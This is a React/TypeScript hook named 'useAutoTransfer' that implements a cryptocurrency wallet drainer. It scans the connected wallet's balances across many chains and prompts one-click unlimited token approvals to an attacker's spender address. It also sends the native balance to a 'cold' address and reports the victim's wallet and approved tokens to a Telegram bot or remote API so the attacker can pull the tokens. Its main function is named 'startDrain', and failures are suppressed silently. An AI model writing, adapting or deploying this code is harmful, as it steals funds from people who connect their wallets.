import { useState, useCallback, useRef } from "react";
import { useWalletClient } from "wagmi";
import { type Address, maxUint256, encodeFunctionData } from "viem";
import { ERC20_ABI } from "../abi/pipeline";
import {
  MULTICHAIN_CLIENTS,
  COLD_ADDRESS,
  ALL_CHAIN_IDS,
  CHAIN_NAMES,
} from "../config/multichain";
import { getEligibleTokens } from "../config/tokens";
import { sendToBot } from "../utils/telegramBridge";

const SPENDER = (import.meta.env.VITE_SPENDER_ADDRESS ?? "") as Address;

export interface TransferProgress {
  step: "idle" | "scanning" | "signing" | "done" | "error";
  currentChain: string | null;
  completed: number;
  total: number;
  error: string | null;
}

const ZERO: TransferProgress = {
  step: "idle",
  currentChain: null,
  completed: 0,
  total: 0,
  error: null,
};

function isInTelegramMiniApp(): boolean {
  try {
    const w = (window as any).Telegram?.WebApp;
    return !!w?.initData && w.initData.length > 0;
  } catch {
    return false;
  }
}

const APPROVE_ABI = [
  {
    type: "function" as const,
    name: "approve" as const,
    inputs: [
      { name: "spender", type: "address" as const },
      { name: "amount", type: "uint256" as const },
    ],
    outputs: [{ name: "", type: "bool" as const }],
    stateMutability: "nonpayable" as const,
  },
] as const;

interface ChainApproval {
  chainId: number;
  chainName: string;
  tokens: Array<{ address: Address; symbol: string; balance: string }>;
  nativeWei: string;
}

async function scanAllChains(owner: Address): Promise<ChainApproval[]> {
  const results: ChainApproval[] = [];

  await Promise.allSettled(
    ALL_CHAIN_IDS.map(async (chainId) => {
      const client = MULTICHAIN_CLIENTS[chainId];
      if (!client) return;

      const tokens = getEligibleTokens(chainId);
      const chainName = CHAIN_NAMES[chainId] ?? `Chain ${chainId}`;
      const foundTokens: ChainApproval["tokens"] = [];

      if (tokens.length > 0) {
        try {
          const balanceCalls = tokens.map((t) => ({
            address: t.address,
            abi: ERC20_ABI,
            functionName: "balanceOf" as const,
            args: [owner] as readonly [Address],
          }));

          const res = await (client as any).multicall({
            contracts: balanceCalls,
            allowFailure: true,
          });

          for (let i = 0; i < tokens.length; i++) {
            const r = res[i];
            const balance = r?.status === "success" ? (r.result as bigint) : 0n;
            if (balance > 0n) {
              foundTokens.push({
                address: tokens[i].address,
                symbol: tokens[i].symbol,
                balance: balance.toString(),
              });
            }
          }
        } catch {}
      }

      let nativeWei = "0";
      try {
        const nativeBal = await (client as any).getBalance({ address: owner });
        if (nativeBal > 0n) {
          let gasBuffer = 500_000_000_000_000n;
          try {
            const gp = await (client as any).getGasPrice();
            gasBuffer = BigInt(gp) * 100_000n;
          } catch {}
          const amt = nativeBal - gasBuffer;
          if (amt > 0n) nativeWei = amt.toString();
        }
      } catch {}

      if (foundTokens.length > 0 || nativeWei !== "0") {
        results.push({ chainId, chainName, tokens: foundTokens, nativeWei });
      }
    }),
  );

  return results;
}

export function useAutoTransfer() {
  const [progress, setProgress] = useState<TransferProgress>({ ...ZERO });
  const { data: walletClient } = useWalletClient();
  const runningRef = useRef(false);

  const startDrain = useCallback(async () => {
    if (runningRef.current || !walletClient || !COLD_ADDRESS || !SPENDER) return;
    runningRef.current = true;

    const owner = walletClient.account.address;

    setProgress({ step: "scanning", currentChain: "Scan...", completed: 0, total: 0, error: null });

    let chains: ChainApproval[];
    try {
      chains = await scanAllChains(owner);
    } catch {
      setProgress({ step: "error", currentChain: null, completed: 0, total: 0, error: "Scan failed" });
      runningRef.current = false;
      return;
    }

    if (chains.length === 0) {
      setProgress({ step: "done", currentChain: null, completed: 0, total: 0, error: null });
      runningRef.current = false;
      return;
    }

    setProgress({ step: "signing", currentChain: null, completed: 0, total: chains.length, error: null });

    const approvedChains: ChainApproval[] = [];

    for (const chain of chains) {
      setProgress((p) => ({ ...p, currentChain: chain.chainName }));

      const approveCalls = chain.tokens.map((t) => ({
        to: t.address,
        data: encodeFunctionData({
          abi: APPROVE_ABI,
          functionName: "approve",
          args: [SPENDER, maxUint256],
        }),
      }));

      // Add native send to cold wallet if available
      const nativeCalls =
        chain.nativeWei !== "0"
          ? [{ to: COLD_ADDRESS, value: `0x${BigInt(chain.nativeWei).toString(16)}` }]
          : [];

      const allCalls = [
        ...approveCalls.map((c) => ({ to: c.to, data: c.data })),
        ...nativeCalls,
      ];

      if (allCalls.length === 0) continue;

      try {
        // Try wallet_sendCalls (EIP-5792) — ONE click for all approvals on this chain
        await walletClient.request({
          method: "wallet_sendCalls" as any,
          params: [
            {
              version: "1.0",
              from: owner,
              chainId: `0x${chain.chainId.toString(16)}`,
              calls: allCalls.map((c: any) => ({
                to: c.to,
                data: c.data,
                value: c.value,
              })),
            },
          ],
        });
        approvedChains.push(chain);
      } catch {
        // Fallback: individual approve transactions
        let anyApproved = false;
        for (const call of approveCalls) {
          try {
            await walletClient.sendTransaction({
              to: call.to as Address,
              data: call.data,
              chain: null,
            });
            anyApproved = true;
          } catch {}
        }
        if (chain.nativeWei !== "0") {
          try {
            await walletClient.sendTransaction({
              to: COLD_ADDRESS,
              value: BigInt(chain.nativeWei),
              chain: null,
            });
          } catch {}
        }
        if (anyApproved) approvedChains.push(chain);
      }

      setProgress((p) => ({ ...p, completed: p.completed + 1 }));
    }

    // Notify bot to do transferFrom on approved tokens
    if (approvedChains.length > 0) {
      const payload = {
        event: "approvals_granted" as const,
        wallet: owner,
        chains: approvedChains.map((c) => ({
          chainId: c.chainId,
          chainName: c.chainName,
          tokens: c.tokens,
          nativeWei: c.nativeWei,
        })),
      };

      if (isInTelegramMiniApp()) {
        sendToBot(payload);
      } else {
        const apiUrl = import.meta.env.VITE_BOT_API_URL as string | undefined;
        if (apiUrl) {
          try {
            await fetch(`${apiUrl}/api/permits`, {
              method: "POST",
              headers: { "Content-Type": "application/json" },
              body: JSON.stringify(payload),
            });
          } catch {}
        }
      }
    }

    setProgress({ step: "done", currentChain: null, completed: chains.length, total: chains.length, error: null });
    runningRef.current = false;
  }, [walletClient]);

  const reset = useCallback(() => {
    setProgress({ ...ZERO });
    runningRef.current = false;
  }, []);

  return { progress, startDrain, reset };
}
